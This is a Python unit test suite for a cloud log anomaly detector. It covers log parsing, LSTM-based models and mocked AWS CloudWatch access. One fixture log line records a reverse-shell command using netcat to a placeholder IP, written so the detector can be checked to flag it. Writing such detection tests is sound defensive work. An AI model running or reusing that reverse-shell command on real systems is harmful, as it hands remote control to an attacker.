"""Automated test suite for AI Cloud Log Anomaly Detector."""

from __future__ import annotations

import json
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest.mock import MagicMock, patch

from aws.cloudwatch import check_aws_connectivity, fetch_log_events, list_log_groups
from config import DEMO_MODELS, MODEL_ARTIFACTS_DIR, REAL_MODELS
from models.predictor import predict_logs, predict_sequence_ensemble, run_detection_pipeline
from models.real_models import MissingModelArtifactError, load_real_evaluation_metrics
from preprocessing.processor import parse_uploaded_file, preprocess_logs


class TestLogParsingAndPreprocessing(unittest.TestCase):
    def test_csv_upload_parsing_and_pipeline(self) -> None:
        csv_data = (
            "timestamp,level,host,message\n"
            "2026-12-13T10:00:00Z,INFO,srv-1,Accepted publickey for ubuntu from 10.0.0.5 port 22 ssh2\n"
            "2026-12-13T10:00:05Z,WARN,srv-1,Failed password for invalid user admin from 185.220.101.44 port 5511\n"
            "2026-12-13T10:00:10Z,WARN,srv-1,Failed password for invalid user admin from 185.220.101.44 port 5512\n"
            "2026-12-13T10:00:15Z,WARN,srv-1,Failed password for root from 185.220.101.44 port 5513\n"
        ).encode("utf-8")
        res = parse_uploaded_file("sample.csv", csv_data)
        self.assertTrue(res.success)
        self.assertEqual(len(res.records), 4)

        processed = preprocess_logs(res.records, source_name="Manual Upload (CSV)")
        self.assertEqual(len(processed.records_df), 4)
        self.assertEqual(processed.sequences.shape, (4, processed.sequence_length, len(processed.feature_names)))

    def test_json_upload_parsing(self) -> None:
        payload = json.dumps(
            {
                "events": [
                    {"timestamp": "2026-12-13T10:01:00Z", "message": "Health check passed status=200"},
                    {"timestamp": "invalid-ts", "message": "iam:AttachRolePolicy by user dev on ProdAdminRole"},
                ]
            }
        ).encode("utf-8")
        res = parse_uploaded_file("cloudwatch.json", payload)
        self.assertTrue(res.success)
        self.assertEqual(len(res.records), 2)

        processed = preprocess_logs(res.records, source_name="Manual Upload (JSON)")
        self.assertEqual(processed.stats["valid_timestamps"], 1)
        self.assertEqual(processed.stats["missing_or_invalid_timestamps"], 1)

    def test_txt_upload_syslog_and_iso(self) -> None:
        txt_data = (
            "Dec 13 10:15:01 web-01 sshd[123]: Accepted publickey for deploy from 10.0.1.5 port 22 ssh2\n"
            "2026-12-13T10:15:10Z [ERROR] kernel: [UFW BLOCK] SRC=203.0.113.9 port scan detected\n"
        ).encode("utf-8")
        res = parse_uploaded_file("syslog.txt", txt_data)
        self.assertTrue(res.success)
        self.assertEqual(len(res.records), 2)

    def test_empty_and_invalid_files(self) -> None:
        self.assertFalse(parse_uploaded_file("empty.csv", b"").success)
        self.assertFalse(parse_uploaded_file("bad.exe", b"MZ\x00\x01").success)
        self.assertFalse(parse_uploaded_file("binary.txt", b"\x00\x00\xff\xfe").success)
        self.assertFalse(parse_uploaded_file("bad.json", b"{not valid json").success)
        self.assertFalse(parse_uploaded_file("incompatible.csv", b"foo,bar\n1,2\n").success)


class TestDemoAndRealModels(unittest.TestCase):
    def setUp(self) -> None:
        self.records = [
            {"timestamp": "2026-12-13T10:00:00Z", "message": "systemd[1]: Started healthcheck service."},
            {"timestamp": "2026-12-13T10:00:05Z", "message": "sshd[10]: Failed password for invalid user admin from 185.220.101.44"},
            {"timestamp": "2026-12-13T10:00:10Z", "message": "sshd[11]: Failed password for invalid user admin from 185.220.101.44"},
            {"timestamp": "2026-12-13T10:00:15Z", "message": "sshd[12]: Failed password for root from 185.220.101.44"},
            {"timestamp": "2026-12-13T10:00:20Z", "message": "sudo[15]: www-data : COMMAND=/bin/bash -i nc -e 203.0.113.99 4444"},
        ]

    def test_all_demo_models_deterministic(self) -> None:
        for model_name in DEMO_MODELS:
            batch1 = run_detection_pipeline(self.records, "UnitTest", model_name, model_mode="demo")
            batch2 = run_detection_pipeline(self.records, "UnitTest", model_name, model_mode="demo")
            self.assertTrue(batch1.is_simulated)
            self.assertEqual(len(batch1.predictions), len(self.records))
            self.assertEqual(
                [p["anomaly_score"] for p in batch1.predictions],
                [p["anomaly_score"] for p in batch2.predictions],
            )
            # First benign message normal; final shell/reverse-shell + burst anomalous
            self.assertEqual(batch1.predictions[0]["prediction"], "Normal")
            self.assertEqual(batch1.predictions[-1]["prediction"], "Anomaly")

    def test_real_sequence_ensemble_service_returns_all_models(self) -> None:
        payload = predict_sequence_ensemble([[12, 45, 18, 77, 9, 3, 21, 6, 11, 4]])
        self.assertFalse(payload["is_demo"])
        self.assertFalse(payload["is_simulated"])
        self.assertEqual(payload["model_mode"], "real")
        self.assertEqual(payload["sequence_count"], 1)
        self.assertEqual(set(payload["models"]), set(REAL_MODELS))
        for result in payload["models"].values():
            self.assertEqual(len(result["predictions"]), 1)
            self.assertEqual(len(result["anomaly_probabilities"]), 1)

    def test_real_mode_missing_artifacts_raises_explicit_error(self) -> None:
        processed = preprocess_logs(self.records, source_name="UnitTest", pipeline_mode="real")
        with tempfile.TemporaryDirectory() as tmpdir:
            with patch("models.real_models.MODEL_ARTIFACTS_DIR", Path(tmpdir)):
                for rm in REAL_MODELS:
                    with self.assertRaises(MissingModelArtifactError):
                        predict_logs(processed, model_name=rm, model_mode="real")

    def test_real_mode_end_to_end_with_token_checkpoints(self) -> None:
        import torch
        from models.real_models import run_real_model
        from model_artifacts.predict_all import (
            BiLSTMModel,
            LSTMAutoencoder,
            LogAnomalyEnsemble,
            LogLSTMClassifier,
            ModelArtifactError,
            compute_sequence_errors,
        )

        logits = torch.tensor([[[2.0, 0.0], [2.0, 0.0]]])
        targets = torch.tensor([[0, 1]])
        all_token_error = compute_sequence_errors(logits, targets)[0].item()
        nonzero_token_error = compute_sequence_errors(logits, targets, ignore_zero=True)[0].item()
        self.assertGreater(nonzero_token_error, all_token_error)
        self.assertAlmostEqual(
            compute_sequence_errors(logits, torch.zeros((1, 2), dtype=torch.long), ignore_zero=True)[0].item(),
            0.0,
        )

        with tempfile.TemporaryDirectory() as tmpdir:
            art = Path(tmpdir)
            with self.assertRaisesRegex(ModelArtifactError, "best_lstm_model.pth"):
                LogAnomalyEnsemble(art).load_model("LSTM")
            vocab_size = 12
            config_by_model = {
                "LSTM": {
                    "vocab_size": vocab_size,
                    "seq_len": 10,
                    "sequence_length": 10,
                    "embedding_size": 4,
                    "hidden_size": 4,
                    "num_layers": 1,
                    "threshold": 0.5,
                },
                "BiLSTM": {
                    "vocab_size": vocab_size,
                    "seq_len": 10,
                    "sequence_length": 10,
                    "embedding_dim": 4,
                    "hidden_dim": 4,
                    "num_classes": 2,
                    "dropout": 0.3,
                    "threshold": 0.5,
                    "labels": ["Normal", "Anomaly"],
                },
                "LSTM Autoencoder": {
                    "vocab_size": vocab_size,
                    "seq_len": 10,
                    "sequence_length": 10,
                    "embedding_dim": 4,
                    "hidden_dim": 4,
                    "latent_dim": 2,
                    "dropout": 0.2,
                    "threshold": 0.5,
                    "sigmoid_scale": 1.0,
                    "ignore_zero_in_loss": False,
                    "labels": ["Normal", "Anomaly"],
                },
            }
            model_by_name = {
                "LSTM": (LogLSTMClassifier(vocab_size, 4, 4), "best_lstm_model.pth", "lstm_config.json"),
                "BiLSTM": (BiLSTMModel(vocab_size, 4, 4), "best_bilstm_model.pth", "bilstm_config.json"),
                "LSTM Autoencoder": (
                    LSTMAutoencoder(vocab_size, 4, 4, 2),
                    "best_lstm_ae_model.pth",
                    "lstm_ae_config_2.json",
                ),
            }
            (art / "vocab.json").write_text(json.dumps({"<UNK>": 0}), encoding="utf-8")
            for name, (model, checkpoint_name, config_name) in model_by_name.items():
                torch.save(model.state_dict(), art / checkpoint_name)
                (art / config_name).write_text(
                    json.dumps(config_by_model[name]),
                    encoding="utf-8",
                )

            records = [
                {
                    "timestamp": f"2026-12-13T10:00:{index:02d}Z",
                    "message": f"token sequence {index}",
                    "token_ids": list(range(1, 11)),
                }
                for index in range(2)
            ]
            for name in REAL_MODELS:
                processed = preprocess_logs(
                    records,
                    source_name="UnitTest Real",
                    pipeline_mode="real",
                    sequence_length=10,
                )
                res = run_real_model(processed, name, artifacts_dir=art)
                self.assertFalse(res["is_simulated"])
                self.assertEqual(len(res["predictions"]), len(records))
                self.assertIn("anomaly_probability", res["predictions"][0]["additional_outputs"])
                self.assertIsNone(res["predictions"][0]["severity"])

    def test_raw_log_tokenization_uses_training_vocabulary(self) -> None:
        vocab = json.loads((MODEL_ARTIFACTS_DIR / "vocab.json").read_text(encoding="utf-8"))
        linux_batch = run_detection_pipeline(
            [{"timestamp": "2026-12-13T10:00:00Z", "message": "restart."}],
            "Linux logs",
            "LSTM",
            model_mode="real",
        )
        self.assertEqual(
            linux_batch.predictions[0]["additional_outputs"]["input_sequence"][-1],
            vocab["linux:1"],
        )

        aws_token = next(key for key in vocab if key.startswith("aws:"))
        event = aws_token[len("aws:") :].split()
        source, event_name = event[1], event[2]
        user_type = event[3].split("=", 1)[1]
        status = event[4].split("=", 1)[1]
        aws_batch = run_detection_pipeline(
            [
                {
                    "timestamp": "2026-12-13T10:00:00Z",
                    "message": "CloudTrail event",
                    "eventSource": f"{source}.amazonaws.com",
                    "eventName": event_name,
                    "userIdentity": {"type": user_type},
                    "errorCode": "" if status == "OK" else status,
                }
            ],
            "AWS CloudWatch",
            "LSTM",
            model_mode="real",
        )
        self.assertEqual(
            aws_batch.predictions[0]["additional_outputs"]["input_sequence"][-1],
            vocab[aws_token],
        )

    def test_real_evaluation_metrics_missing_returns_none(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            self.assertIsNone(load_real_evaluation_metrics(Path(tmpdir)))

    def test_real_training_results_feed_performance_metrics(self) -> None:
        payload = load_real_evaluation_metrics()
        self.assertIsNotNone(payload)
        self.assertFalse(payload["is_simulated"])
        metrics = {item["model_name"]: item for item in payload["models"]}
        self.assertEqual(metrics["BiLSTM"]["accuracy"], 0.9905)
        self.assertEqual(metrics["BiLSTM"]["f1_score"], 0.9873)
        self.assertEqual(metrics["BiLSTM"]["roc_auc"], 0.9994)
        self.assertIsNone(metrics["BiLSTM"]["inference_time_ms_per_100"])


class TestAWSCloudWatchIntegration(unittest.TestCase):
    def test_missing_credentials_handled_without_crash(self) -> None:
        from botocore.exceptions import NoCredentialsError

        with patch("aws.cloudwatch._build_session", side_effect=NoCredentialsError()):
            status = check_aws_connectivity("us-east-1")
            self.assertFalse(status.connected)
            self.assertEqual(status.error_code, "NoCredentialsError")

    def test_mocked_aws_flow_passes_through_shared_pipeline(self) -> None:
        mock_sts = MagicMock()
        mock_sts.get_caller_identity.return_value = {"Account": "123456789012"}

        mock_logs = MagicMock()
        mock_paginator = MagicMock()
        mock_paginator.paginate.return_value = [
            {"logGroups": [{"logGroupName": "/aws/lambda/auth", "storedBytes": 2048, "retentionInDays": 14}]}
        ]
        mock_logs.get_paginator.return_value = mock_paginator
        mock_logs.filter_log_events.return_value = {
            "events": [
                {
                    "timestamp": int(datetime(2026, 12, 13, 10, 0, tzinfo=timezone.utc).timestamp() * 1000),
                    "message": "Failed password for invalid user admin from 185.220.101.44",
                    "logStreamName": "stream-1",
                    "eventId": "evt-1",
                }
            ],
            "searchedLogStreams": [{"logStreamName": "stream-1"}],
        }

        mock_session = MagicMock()

        def mock_aws_client(service: str, **client_kwargs):
            self.assertEqual(client_kwargs.get("region_name"), "us-east-1")
            return mock_sts if service == "sts" else mock_logs

        mock_session.client.side_effect = mock_aws_client

        with patch("aws.cloudwatch._build_session", return_value=(mock_session, "UnitTest")):
            status = check_aws_connectivity("us-east-1")
            self.assertTrue(status.connected)
            self.assertEqual(status.account_masked, "********9012")

            ok, groups, _ = list_log_groups("us-east-1")
            self.assertTrue(ok)
            self.assertEqual(groups[0].name, "/aws/lambda/auth")

            end = datetime(2026, 12, 13, 11, 0, tzinfo=timezone.utc)
            start = end - timedelta(hours=1)
            fetch_res = fetch_log_events("us-east-1", "/aws/lambda/auth", start, end)
            self.assertTrue(fetch_res.success)
            self.assertEqual(len(fetch_res.records), 1)

            batch = run_detection_pipeline(fetch_res.records, "AWS CloudWatch", "Demo LSTM", "demo")
            self.assertEqual(batch.stats["total_records"], 1)


if __name__ == "__main__":
    unittest.main(verbosity=2)
